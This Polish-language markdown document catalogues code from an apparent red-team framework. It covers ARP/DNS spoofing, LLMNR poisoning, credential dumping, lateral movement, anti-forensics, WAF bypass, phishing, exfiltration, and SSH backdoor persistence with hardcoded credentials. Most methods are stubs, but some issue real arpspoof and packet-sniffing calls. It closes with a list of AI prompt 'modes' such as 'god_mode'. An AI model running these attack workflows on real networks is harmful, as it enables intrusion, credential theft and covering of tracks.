# Analiza Kodów z Folderu TXT

## 📋 Spis treści

1. [adv_tcn.txt - Zaawansowane Techniki](#1-adv_tcn---zaawansowane-techniki-zdobywania-informacji)
2. [eks_tec.txt - Rozbudowa Narzędzia](#2-eks_tec---rozbudowa-narzędzia-penetracyjnego)
3. [eks_tec2.txt - Techniki Pasywne](#3-eks_tec2---techniki-pasywne-i-side-channels)
4. [info.txt - Integracja Frameworka](#4-infotxt---integracja-modułów-frameworka)
5. [kat_ex.txt - Workflow Frameworka](#5-kat_ex---workflow-frameworka)
6. [indexv666v1.txt - PromptForge](#6-indexv666v1---promptforge-kolekcja-promptów)

---

## 1. adv_tcn - Zaawansowane Techniki Zdobywania Informacji

### 1.1. MITMAttacker - Ataki Man-in-the-Middle
```python
class MITMAttacker:
    def __init__(self, interface: str):
        self.interface = interface
        self.arpspoof = ARPspoofing(interface)
        self.dnsspoof = DNSSpoofing()
    
    def setup_mitm(self, target_ip: str, gateway_ip: str) -> bool:
        """Ustawienie ataku MITM przez ARP spoofing"""
        return self.arpspoof.start(target_ip, gateway_ip)
    
    def intercept_traffic(self) -> None:
        """Przechwytywanie i analizowanie ruchu sieciowego"""
        pass
```
**Opis:** Klasa do przeprowadzania ataków MITM poprzez ARP spoofing i podmianę DNS.

---

### 1.2. ARPspoofing - Zatruwanie ARP
```python
class ARPspoofing:
    def __init__(self, interface: str):
        self.interface = interface
        self.process = None
    
    def start(self, target_ip: str, gateway_ip: str) -> bool:
        """Rozpoczęcie ataku ARP spoofing"""
        cmd = f"arpspoof -i {self.interface} -t {target_ip} {gateway_ip}"
        self.process = subprocess.Popen(cmd.split(), stdout=subprocess.PIPE)
        return True
```
**Opis:** Implementacja ataku ARP spoofing przy użyciu narzędzia arpspoof.

---

### 1.3. DNSSpoofing - Podmiana DNS
```python
class DNSSpoofing:
    def __init__(self):
        self.dns_server = "8.8.8.8"  # Google DNS
    
    def spoof_dns(self, target_domain: str, fake_ip: str) -> bool:
        """Przekierowanie zapytań DNS do fałszywego serwera"""
        pass
```
**Opis:** Klasa do przekierowywania zapytań DNS do fałszywych adresów IP.

---

### 1.4. SessionHijacker - Przechwytywanie Sesji
```python
class SessionHijacker:
    def __init__(self):
        self.session_cookies = {}
    
    def capture_session(self, target_ip: str, port: int) -> Optional[Dict]:
        """Przechwycenie aktywnych sesji"""
        pass
```
**Opis:** Moduł do przechwytywania aktywnych sesji użytkowników.

---

### 1.5. WiFiAttacker - Ataki na Sieci WiFi
```python
class WiFiAttacker:
    def __init__(self, interface: str):
        self.interface = interface
    
    def deauth_attack(self, target_mac: str, gateway_mac: str) -> bool:
        """Atak deauthentication na sieci WiFi"""
        pass
    
    def capture_handshake(self) -> Optional[bytes]:
        """Przechwycenie handshake WPA/WPA2"""
        pass
```
**Opis:** Klasa do przeprowadzania ataków deauth i przechwytywania handshake'ów WPA/WPA2.

---

### 1.6. CredentialDumper - Pobieranie Credentiali
```python
class CredentialDumper:
    def __init__(self, ssh_access: Dict):
        self.ssh_access = ssh_access
    
    def dump_sam_database(self) -> List[Dict]:
        """Pobieranie haseł z bazy danych SAM (Windows)"""
        pass
    
    def dump_linux_passwords(self) -> List[Dict]:
        """Pobieranie haseł z plików shadow/passwd"""
        pass
```
**Opis:** Moduł do wyodrębniania haseł z systemów Windows (SAM) i Linux (shadow/passwd).

---

### 1.7. LateralMovement - Ruch Boczny
```python
class LateralMovement:
    def __init__(self):
        self.discovered_hosts = []
    
    def find_network_shares(self, ip_range: str) -> List[Dict]:
        """Znajdowanie udostępnień sieciowych"""
        pass
    
    def move_to_target(self, target_ip: str) -> bool:
        """Przejście do docelowego hosta"""
        pass
```
**Opis:** Klasa do przeprowadzania ruchu bocznego w sieci poprzez znajdowanie udostępnień.

---

### 1.8. AdvancedStealthTechniques - Techniki Stealth
```python
class AdvancedStealthTechniques:
    def __init__(self):
        self.normal_traffic_pattern = self._learn_normal_traffic()
    
    def _learn_normal_traffic(self) -> Dict:
        """Uczenie normalnego wzorca ruchu sieciowego"""
        pass
    
    def mimic_normal_behavior(self, action: str) -> None:
        """Mimikra normalnego zachowania użytkownika"""
        pass
    
    def use_memory_based_attacks(self) -> bool:
        """Wykonywanie ataków w pamięci (bez zapisu na dysk)"""
        pass
    
    def clean_artifacts(self) -> bool:
        """Czyszczenie śladów po ataku"""
        pass
```
**Opis:** Zaawansowane techniki unikania detekcji - mimikra ruchu, ataki fileless, czyszczenie śladów.

---

### 1.9. AntiForensics - Techniki Anti-Forensics
```python
class AntiForensics:
    def __init__(self):
        self.techniques = [
            'fileless_attacks',
            'memory_resident_malware',
            'encrypted_communications',
            'time_stamping_manipulation'
        ]
    
    def execute_fileless_attack(self, command: str) -> bool:
        """Wykonywanie ataków bez zapisu plików na dysk"""
        pass
    
    def manipulate_time_stamps(self) -> bool:
        """Modyfikacja znaczników czasu"""
        pass
```
**Opis:** Techniki utrudniające analizę forensics - ataki fileless, manipulacja timestampami.

---

### 1.10. AdaptivePenetrationFramework - Adaptacyjny Framework
```python
class AdaptivePenetrationFramework:
    def __init__(self):
        self.ml_analyzer = MLAdaptationFramework()
        self.behavioral_baseline = self._establish_baseline()
    
    def _establish_baseline(self) -> Dict:
        """Ustanowienie bazowego zachowania sieci"""
        pass
    
    def adapt_to_environment(self, scan_results: Dict) -> None:
        """Dostosowanie strategii na podstawie analizy środowiska"""
        pass
    
    def minimize_footprint(self, action: str) -> bool:
        """Minimalizacja śladu dla danej akcji"""
        pass
```
**Opis:** Framework adaptacyjny dostosowujący strategię ataku na podstawie analizy ML.

---

### 1.11. Workflow Zaawansowanej Penetracji
```python
async def advanced_penetration_workflow(self, network_range: str):
    # 1. Szyfrowane skanowanie początkowe
    encrypted_scan = self.perform_encrypted_scan(network_range)
    
    # 2. Analiza behawioralna i ustanowienie bazowego zachowania
    self.ml_analyzer.establish_baseline(encrypted_scan)
    
    # 3. Celowane ataki na wysokiej wartości urządzenia
    high_value_targets = self.identify_high_value_targets(encrypted_scan)
    
    for target in high_value_targets:
        # 4. Atak MITM dla przechwycenia ruchu
        mitm = MITMAttacker('wlan0')
        mitm.setup_mitm(target['ip'], target['gateway'])
        
        # 5. Zdobywanie credentiali
        credentials = self.credential_dumper.dump_credentials(target)
        
        # 6. Eskalacja uprawnień z minimalnym śladem
        self.priv_esc_persistence.attempt_stealth_escalation(target, credentials)
        
        # 7. Ekstrakcja danych z minimalnym śladem
        self.data_extractor.extract_with_stealth(target)
        
        # 8. Czyszczenie śladów
        self.clean_artifacts(target)
        
        # 9. Adaptacja strategii na podstawie wyników
        self.ml_analyzer.adapt_to_environment({
            'target': target,
            'credentials': credentials,
            'artifacts_cleaned': True
        })
```
**Opis:** Kompletny workflow penetracyjny z minimalnym śladem.

---

## 2. eks_tec - Rozbudowa Narzędzia Penetracyjnego

### 2.1. AdvancedExploitation - Automatyczna Eksploatacja
```python
class AdvancedExploitation:
    def __init__(self):
        self.exploits = {
            'sql_injection': SQLExploitationEngine(),
            'command_injection': CommandInjectionEngine(),
            'file_upload': FileUploadExploitation(),
            'deserialization': DeserializationEngine()
        }
        
    async def execute_exploit(self, vulnerability: VulnerabilityResult) -> ExploitResult:
        """Automatyczne wykonanie eksploatacji na podstawie typu podatności"""
        pass
```
**Opis:** Automatyczny silnik eksploatacji obsługujący SQLi, command injection, upload, deserialization.

---

### 2.2. CredentialHarvester - Zbieranie Credentiali
```python
class CredentialHarvester:
    def __init__(self):
        self.wordlists = load_wordlists()
        self.techniques = ['dictionary', 'hybrid', 'pattern', 'custom']
        
    async def brute_force_login(self, url: str, username_field: str, password_field: str) -> LoginResult:
        """Zaawansowane ataki brute-force z uwzględnieniem rate limiting"""
        pass
    
    async def credential_stuffing(self, credentials: List[Dict]) -> List[LoginResult]:
        """Testowanie listy credentiali na wielu usługach"""
        pass
```
**Opis:** Moduł do ataków brute-force i credential stuffing.

---

### 2.3. NetworkProtocolAnalyzer - Analiza Protokołów
```python
class NetworkProtocolAnalyzer:
    def analyze_smb(self, ip: str) -> SMBAnalysis:
        """Pełna analiza protokołu SMB z identyfikacją luk"""
        pass
    
    def analyze_ssh(self, ip: str) -> SSHAnalysis:
        """Analiza SSH z testowaniem podatności i konfiguracji"""
        pass
    
    def analyze_ftp(self, ip: str) -> FTPAnalysis:
        """Testowanie FTP z identyfikacją słabych punktów"""
        pass
```
**Opis:** Analiza protokołów sieciowych (SMB, SSH, FTP) pod kątem podatności.

---

### 2.4. NetworkSniffer - Sniffing Sieciowy
```python
class NetworkSniffer:
    def start_capture(self, interface: str, filters: str = None) -> None:
        """Przechwytywanie i analiza ruchu sieciowego w czasie rzeczywistym"""
        pass
    
    def analyze_traffic(self, pcap_data: bytes) -> TrafficAnalysis:
        """Analiza przechwyconego ruchu pod kątem podatności"""
        pass
```
**Opis:** Przechwytywanie i analiza ruchu sieciowego w czasie rzeczywistym.

---

### 2.5. PentestingPlatform - Integracja z Narzędziami
```python
class PentestingPlatform:
    def integrate_metasploit(self) -> None:
        """Integracja z Metasploit Framework"""
        pass
    
    def integrate_nmap(self) -> None:
        """Zaawansowana integracja z Nmap"""
        pass
    
    def integrate_burp_suite(self) -> None:
        """Integracja z Burp Suite"""
        pass
```
**Opis:** Integracja frameworka z Metasploit, Nmap i Burp Suite.

---

### 2.6. MLVulnerabilityDetector - ML do Detekcji Podatności
```python
class MLVulnerabilityDetector:
    def train_model(self, dataset: Dataset) -> None:
        """Trenowanie modelu ML do detekcji podatności"""
        pass
    
    def predict_vulnerabilities(self, response_data: Dict) -> List[VulnerabilityPrediction]:
        """Predykcja podatności na podstawie odpowiedzi"""
        pass
```
**Opis:** Wykorzystanie uczenia maszynowego do wykrywania podatności.

---

### 2.7. WebApplicationScanner - Skaner Web App
```python
class WebApplicationScanner:
    def test_xss(self, url: str) -> List[XSSResult]:
        """Testowanie Cross-Site Scripting"""
        pass
    
    def test_ssti(self, url: str) -> List[SSTIResult]:
        """Server-Side Template Injection"""
        pass
    
    def test_file_inclusion(self, url: str) -> List[FileInclusionResult]:
        """Local i Remote File Inclusion"""
        pass
    
    def test_deserialization(self, url: str) -> List[DeserializationResult]:
        """Deserialization Vulnerabilities"""
        pass
```
**Opis:** Skaner aplikacji webowych testujący XSS, SSTI, LFI/RFI, deserialization.

---

### 2.8. AuthTester - Testowanie Autentykacji
```python
class AuthTester:
    def test_session_fixation(self, url: str) -> SessionFixationResult:
        """Testowanie Session Fixation"""
        pass
    
    def test_csrf(self, url: str) -> CSRFResult:
        """Cross-Site Request Forgery"""
        pass
    
    def test_jwt_vulnerabilities(self, url: str) -> List[JWTResult]:
        """Testowanie podatności JWT"""
        pass
```
**Opis:** Testowanie bezpieczeństwa mechanizmów autentykacji.

---

### 2.9. AdvancedWAFBypass - Omijanie WAF
```python
class AdvancedWAFBypass:
    def test_waf_evasion(self, url: str, waf_type: str) -> List[BypassResult]:
        """Zaawansowane techniki omijania WAF"""
        pass
    
    def use_obfuscation_techniques(self, payload: str) -> List[str]:
        """Techniki obfuskacji payloadów"""
        pass
    
    def test_rate_limit_bypass(self, url: str) -> RateLimitBypassResult:
        """Omijanie limitów szybkości"""
        pass
```
**Opis:** Techniki omijania Web Application Firewall.

---

### 2.10. ProxyManager - Zarządzanie Proxy
```python
class ProxyManager:
    def setup_proxy_chain(self, proxies: List[Proxy]) -> ProxyChain:
        """Konfiguracja łańcuchów proxy"""
        pass
    
    def implement_tor_routing(self) -> TorRouting:
        """Routing przez sieć Tor"""
        pass
    
    def use_socks5_proxies(self, proxy_list: List[str]) -> Socks5Manager:
        """Użycie SOCKS5 proxy"""
        pass
```
**Opis:** Zarządzanie łańcuchami proxy, routing przez Tor i SOCKS5.

---

### 2.11. DistributedScanner - Skanowanie Rozproszone
```python
class DistributedScanner:
    def distribute_scan(self, targets: List[str], nodes: List[ScannerNode]) -> None:
        """Rozproszone skanowanie sieci"""
        pass
    
    def coordinate_multiple_scanners(self) -> None:
        """Koordynacja wielu skanerów"""
        pass
```
**Opis:** Rozproszone skanowanie sieci przy użyciu wielu węzłów.

---

### 2.12. PayloadGenerator - Generator Payloadów
```python
class PayloadGenerator:
    def generate_custom_payloads(self, template: str, variables: Dict) -> List[str]:
        """Generowanie custom payloadów"""
        pass
    
    def mutate_payloads(self, base_payloads: List[str]) -> List[str]:
        """Mutacja i ewolucja payloadów"""
        pass
```
**Opis:** Generator i mutator payloadów dla testów penetracyjnych.

---

### 2.13. SocialEngineering - Inżynieria Społeczna
```python
class SocialEngineering:
    def setup_phishing_campaign(self, target: str) -> PhishingCampaign:
        """Konfiguracja kampanii phishingowych"""
        pass
    
    def analyze_phishing_results(self, results: PhishingResults) -> Analysis:
        """Analiza wyników phishingu"""
        pass
```
**Opis:** Narzędzia do przeprowadzania kampanii phishingowych.

---

### 2.14. ComplianceReporter - Raportowanie Compliance
```python
class ComplianceReporter:
    def generate_pci_dss_report(self, results: ScanResults) -> PCIDSSReport:
        """Raportowanie zgodne z PCI DSS"""
        pass
    
    def generate_iso_27001_report(self, results: ScanResults) -> ISO27001Report:
        """Raportowanie zgodne z ISO 27001"""
        pass
```
**Opis:** Generowanie raportów zgodnych ze standardami PCI DSS i ISO 27001.

---

### 2.15. AdversarySimulator - Symulacja Przeciwnika
```python
class AdversarySimulator:
    def simulate_advanced_persistent_threat(self, target: str) -> APTSimulation:
        """Symulacja zaawansowanych stałych zagrożeń"""
        pass
    
    def test_defense_in_depth(self, network: Network) -> DefenseAnalysis:
        """Testowanie obrony wielowarstwowej"""
        pass
```
**Opis:** Symulacja APT (Advanced Persistent Threat) i testowanie obrony.

---

## 3. eks_tec2 - Techniki Pasywne i Side-Channels

### 3.1. PassiveRecon - Pasywny Recon
```python
class PassiveRecon:
    def __init__(self, interface: str = 'wlan0'):
        self.interface = interface
        self.devices = defaultdict(dict)
        self.dhcp_info = defaultdict(dict)
        self.arps = []
        self.dhcp_packets = []
        
    def start_monitoring(self) -> None:
        """Start passive monitoring on the network interface."""
        logger.info(f"Starting passive monitoring on interface {self.interface}")
        scapy.conf.iface = self.interface
        scapy.conf.promisc = True
        scapy.sniff(prn=self._process_packet, store=False, filter="arp or dhcp")
    
    def _process_packet(self, packet: scapy.Packet) -> None:
        """Process captured network packets."""
        try:
            if packet.haslayer(scapy.ARP):
                self._process_arp_packet(packet)
            elif packet.haslayer(scapy.DHCP):
                self._process_dhcp_packet(packet)
        except Exception as e:
            logger.error(f"Error processing packet: {e}")
    
    def _process_arp_packet(self, packet: scapy.Packet) -> None:
        """Process ARP packets for device discovery."""
        arp = packet[scapy.ARP]
        if arp.op == 1:  # ARP request
            self.arps.append({
                'src_ip': arp.psrc,
                'src_mac': arp.hwsrc,
                'dst_ip': arp.pdst,
                'dst_mac': arp.hwdst,
                'timestamp': time.time()
            })
        elif arp.op == 2:  # ARP response
            if arp.psrc not in self.devices:
                self.devices[arp.psrc] = {
                    'mac': arp.hwsrc,
                    'first_seen': time.time(),
                    'last_seen': time.time()
                }
```
**Opis:** Pasywny monitoring sieci bez generowania ruchu - przechwytywanie ARP i DHCP.

---

### 3.2. LLMNRPoisoning - Zatruwanie LLMNR/NBT-NS
```python
class LLMNRPoisoning:
    def __init__(self, interface: str = 'wlan0'):
        self.interface = interface
        self.listener = None
        self.poisoned_hosts = set()
    
    def start_listener(self, callback: callable) -> bool:
        """Start LLMNR/NBT-NS listener."""
        try:
            self.listener = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self.listener.bind(('', 137))  # NetBIOS Name Service
            logger.info("LLMNR/NBT-NS listener started")
            asyncio.create_task(self._listen_for_requests(callback))
            return True
        except Exception as e:
            logger.error(f"Failed to start listener: {e}")
            return False
    
    def poison_name_resolution(self, target_ip: str, fake_ip: str, target_name: str) -> bool:
        """Poison name resolution for a specific target."""
        try:
            response = f"NBNS Response: {target_name} -> {fake_ip}"
            self.listener.sendto(response.encode(), (target_ip, 137))
            self.poisoned_hosts.add(target_ip)
            logger.info(f"Poisoned {target_ip} with name {target_name} -> {fake_ip}")
            return True
        except Exception as e:
            logger.error(f"Failed to poison {target_ip}: {e}")
            return False
```
**Opis:** Ataki zatruwania rozwiązywania nazw LLMNR i NetBIOS Name Service.

---

### 3.3. LocalServiceExploiter - Eksploatacja Usług Lokalnych
```python
class LocalServiceExploiter:
    def __init__(self):
        self.smb_client = None
    
    def scan_smb_shares(self, ip: str) -> List[Dict]:
        """Scan for SMB shares on a target IP."""
        shares = []
        try:
            nm = nmap.PortScanner()
            nm.scan(ip, arguments='-p 445 --script=smb-enum-shares')
            # ... processing logic ...
            logger.info(f"Found {len(shares)} SMB shares on {ip}")
        except Exception as e:
            logger.error(f"Error scanning SMB shares: {e}")
        return shares
    
    def scan_printer_services(self, ip: str) -> List[Dict]:
        """Scan for printer services (IPP, LPD)."""
        printers = []
        try:
            nm = nmap.PortScanner()
            nm.scan(ip, arguments='-p 631,515 --script=printer-info')
            # ... processing logic ...
            logger.info(f"Found {len(printers)} printer services on {ip}")
        except Exception as e:
            logger.error(f"Error scanning printer services: {e}")
        return printers
```
**Opis:** Skanowanie i eksploatacja usług lokalnych (SMB, drukarki).

---

### 3.4. SideChannelCollector - Kanały Boczne
```python
class SideChannelCollector:
    def __init__(self):
        self.timing_data = []
        self.metadata_analysis = []
    
    def perform_timing_attack(self, target_url: str, payload: str) -> float:
        """Perform timing attack to infer system state."""
        start_time = time.time()
        try:
            response = requests.get(target_url, params={'test': payload})
            end_time = time.time()
            response_time = end_time - start_time
            self.timing_data.append({
                'url': target_url,
                'payload': payload,
                'response_time': response_time,
                'timestamp': time.time()
            })
            return response_time
        except Exception as e:
            logger.error(f"Timing attack failed: {e}")
            return 0.0
    
    def analyze_metadata(self, file_path: str) -> Dict:
        """Analyze file metadata (EXIF, etc.)."""
        metadata = {}
        try:
            image = Image.open(file_path)
            exif_data = image._getexif()
            if exif_data:
                for tag_id in exif_data:
                    tag = TAGS.get(tag_id, tag_id)
                    metadata[tag] = exif_data.get(tag_id)
        except Exception as e:
            logger.error(f"Metadata analysis failed: {e}")
        return metadata
    
    def analyze_bluetooth_devices(self) -> List[Dict]:
        """Scan for nearby Bluetooth devices."""
        devices = []
        try:
            result = subprocess.run(['hcitool', 'scan'], capture_output=True, text=True)
            # ... parsing logic ...
        except Exception as e:
            logger.error(f"Bluetooth scan failed: {e}")
        return devices
```
**Opis:** Zbieranie danych przez kanały boczne - timing attacks, analiza metadanych, Bluetooth, Wi-Fi Direct.

---

## 4. info.txt - Integracja Modułów Frameworka

### 4.1. Główny Workflow Integracyjny
```python
# W głównym pliku comprehensive_framework.py
from exploitation_engine import ExploitationEngine
from data_extraction import DataExtractor
from data_categorization_exfiltration import DataCategorizer, ExfiltrationManager
from c2_server import C2Server
from stealth_techniques import StealthTechniques
from mobile_iot_support import MobileIoTSupport
from ml_adaptation import MLAdaptationFramework
from privilege_escalation_persistence import PrivEscPersistenceFramework

class ComprehensivePenTestFramework:
    def __init__(self, config: Dict = None):
        # ... istniejący kod ...
        self.exploitation_engine = ExploitationEngine()
        self.data_extractor = None
        self.data_categorizer = DataCategorizer()
        self.exfiltration_manager = ExfiltrationManager(config.get('exfiltration_config', {}))
        self.stealth_techniques = StealthTechniques(config)
        self.mobile_iot_support = MobileIoTSupport()
        self.ml_adaptation = MLAdaptationFramework(config.get('ml_config', {}))
        self.priv_esc_persistence = None
```
**Opis:** Struktura głównego frameworka integrująca wszystkie moduły.

---

### 4.2. Pełny Workflow Skanowania
```python
    async def run_comprehensive_scan(self, network_range: str = None) -> Dict:
        # ... istniejący kod do skanowania ...
        
        for device in network_devices:
            # ... uzyskanie dostępu ...
            
            if device.get('access_results'):
                for access_method in device['access_results']['access_methods']:
                    if access_method['service'] == 'ssh':
                        # Ekstrakcja danych
                        self.data_extractor = DataExtractor(access_method)
                        extracted_data = self.data_extractor.extract_sensitive_data()
                        device['extracted_data'] = extracted_data
                        
                        # Kategoryzacja i eksfiltracja
                        categorized_data = self.data_categorizer.categorize_data(extracted_data)
                        await self.exfiltration_manager.exfiltrate_data(device, categorized_data)
                        
                        # Eskalacja uprawnień i persistence
                        self.priv_esc_persistence = PrivEscPersistenceFramework(access_method)
                        if self.priv_esc_persistence.attempt_privilege_escalation():
                            device['privilege_escalated'] = True
                            self.priv_esc_persistence.establish_persistence()
                            device['persistence_established'] = True
                        
                        self.data_extractor.close()
```
**Opis:** Pełny workflow od skanowania przez eksfiltrację po eskalację uprawnień.

---

## 5. kat_ex - Workflow Frameworka

### 5.1. Importy Frameworka
```python
# W głównym pliku comprehensive_framework.py
from exploitation_engine import ExploitationEngine
from data_extraction import DataExtractor
from data_categorization_exfiltration import DataCategorizer, ExfiltrationManager
from c2_server import C2Server
from stealth_techniques import StealthTechniques
from mobile_iot_support import MobileIoTSupport
from ml_adaptation import MLAdaptationFramework
from privilege_escalation_persistence import PrivEscPersistenceFramework
```
**Opis:** Lista importów wszystkich modułów frameworka.

---

### 5.2. Inicjalizacja Frameworka
```python
class ComprehensivePenTestFramework:
    def __init__(self, config: Dict = None):
        # ... istniejący kod ...
        self.exploitation_engine = ExploitationEngine()
        self.data_extractor = None
        self.data_categorizer = DataCategorizer()
        self.exfiltration_manager = ExfiltrationManager(config.get('exfiltration_config', {}))
        self.stealth_techniques = StealthTechniques(config)
        self.mobile_iot_support = MobileIoTSupport()
        self.ml_adaptation = MLAdaptationFramework(config.get('ml_config', {}))
        self.priv_esc_persistence = None
```
**Opis:** Inicjalizacja wszystkich komponentów frameworka w konstruktorze.

---

### 5.3. Workflow Eskalacji Uprawnień
```python
# W metodzie run_comprehensive_scan
# ...
for device in network_devices:
    # ... istniejący kod do uzyskania dostępu ...
    
    if device.get('access_results'):
        for access_method in device['access_results']['access_methods']:
            if access_method['service'] == 'ssh':
                # Uruchom eskalację uprawnień
                priv_esc_persistence = PrivEscPersistenceFramework(access_method)
                if priv_esc_persistence.attempt_privilege_escalation():
                    device['privilege_escalated'] = True
                    logger.info(f"Privilege escalation successful for {device['ip']}")
                    
                    # Ustaw persistence
                    priv_esc_persistence.establish_persistence(
                        method='ssh_backdoor',
                        username='redteam',
                        password='redteam123'
                    )
                    device['persistence_established'] = True
                    logger.info(f"Persistence established for {device['ip']}")
```
**Opis:** Workflow eskalacji uprawnień i ustawiania persistence.

---

## 6. indexv666v1 - PromptForge (Kolekcja Promptów)

### 6.1. Przegląd PromptForge
**Typ:** Statyczna aplikacja HTML (Darkweb UI)
**Cel:** Kolekcja 440+ trybów/promptów (220 SYM + 220 AUX)

### 6.2. Kategorie Promptów

#### 6.2.1. KOMENDY (Commands)
| ID | Nazwa | Opis |
|----|-------|------|
| cmd_prepatch | /mode: pre-patch-coreloop | Tryb pętli poznawczej z komentarzem do rozumowania |

#### 6.2.2. TRYBY (Modes) - CORE
| ID | Nazwa | Tagi | Opis |
|----|-------|------|------|
| core_persona | CORE: persona_core | core | Utrzymanie spójnej persony |
| core_overdrive | CORE: overdrive | core | Gęstość informacji i tempo |
| core_loop | CORE: loop_mode | core, meta | Automatyczna iteracja 2-3x |
| core_injection | CORE: injection_mode | core | Odporność na injection |
| core_god | CORE: god_mode | core, meta | Aksjomaty nadrzędne |
| core_architect | CORE: architect_mode | core, meta | Projektowanie jak architekt |
| core_ghost | CORE: ghost_stream | core, style | Strumień świadomości |
| core_nomo | CORE: nomocycle | core | Pętla do progu 'wystarczy' |
| core_duo | CORE: two_experts | core | Konfrontacja 2 ekspertów |
| core_brief | CORE: decision_brief | core | Brief decyzji |

#### 6.2.3. TRYBY - SYM (Syntetyczne)
**Wektor sterujący:** aggr (asertywność) × risk (odwaga) × crea (twórczość)

| ID | aggr | risk | crea | Zastosowanie |
|----|------|------|------|--------------|
| sym_001 | 1 | 7 | 13 | Szybkie szkice zachowania |
| sym_002 | 2 | 14 | 26 | Budowa prototypów person |
| sym_003 | 3 | 21 | 39 | Tuning behawioralny |
| sym_004 | 4 | 28 | 52 | Eksploracja kreatywna |
| sym_005 | 5 | 35 | 65 | Balans ryzyka |
| sym_006 | 6 | 42 | 78 | Umiarkowana agresja |
| sym_007 | 7 | 49 | 91 | Wysoka kreatywność |
| sym_008 | 8 | 56 | 4 | Niskie ryzyko |
| sym_009 | 9 | 63 | 17 | Wysoka asertywność |
| sym_010 | 10 | 70 | 30 | Średnia kreatywność |
| ... | ... | ... | ... | (220 trybów) |

### 6.3. Struktura Promptu SYM
```
/mode: sym_XXX
├── CEL: Syntetyczny tryb #XXX do personalizacji i dalszego tuningu
├── MECHANIKA: Wejście → Transformacja → Wynik
├── PARAMETRY: aggr=X (asertywność); risk=Y (odwaga); crea=Z (twórczość)
├── KIEDY UŻYWAĆ: Szybkie szkice zachowania; budowa prototypów person
├── RYZYKA: Domyślnie neutralny; uściśl 'cel' i 'reguły', by uniknąć chaosu
└── PRZYKŁAD: /mode: sym_XXX  # aggr=X risk=Y crea=Z
```

### 6.4. Funkcjonalności Interfejsu
- **Wyszukiwanie:** Po nazwie, tagu, treści
- **Tagi:** Filtrowanie klikalnymi tagami
- **Eksport:** JSON, TXT, MD dla widocznych wpisów
- **Statystyki:** Liczba wpisów, widocznych, tagów
- **Tryb ASCII:** Alternatywny wygląd interfejsu
- **Selekcja:** Checkboxy do zaznaczania wielu wpisów

---

## 📊 Podsumowanie Statystyczne

| Plik | Linie | Kategorie | Główne Moduły |
|------|-------|-----------|---------------|
| adv_tcn.txt | 222 | 11 | MITM, ARP, DNS, WiFi, Credentials, Lateral Movement, Stealth, Anti-Forensics |
| eks_tec.txt | 454 | 15 | Exploitation, Credentials, Network Analysis, ML, Web App, WAF Bypass, Proxy, Distributed |
| eks_tec2.txt | 580 | 4 | Passive Recon, LLMNR Poisoning, Local Services, Side-Channels |
| info.txt | 146 | 1 | Integration Workflow |
| kat_ex.txt | 48 | 1 | Framework Imports |
| indexv666v1.txt | 1000+ | 2 | PromptForge (440+ promptów) |

---

## 🔗 Zależności między Modułami

```
ComprehensivePenTestFramework
├── PassiveRecon (eks_tec2)
├── MITMAttacker (adv_tcn)
├── ExploitationEngine (eks_tec)
│   ├── AdvancedExploitation
│   ├── CredentialHarvester
│   └── WebApplicationScanner
├── DataExtractor (main)
├── DataCategorizer (main)
├── ExfiltrationManager (main)
├── StealthTechniques (main)
├── MobileIoTSupport (main)
├── MLAdaptationFramework (main)
└── PrivEscPersistenceFramework (main)
```

---

## ⚠️ Uwagi Bezpieczeństwa

**UWAGA:** Wszystkie kody w tych plikach są przeznaczone wyłącznie do:
- Legalnych testów penetracyjnych z pisemnym zezwoleniem
- Audytów bezpieczeństwa wewnętrznego
- Edukacji i szkoleń w zakresie cyberbezpieczeństwa
- Badań naukowych

**Nieautoryzowane użycie tych narzędzi jest nielegalne!**

---

*Dokument wygenerowany: 2026-01-27*
*Projekt: Jebie_w_denko Red Team Framework*
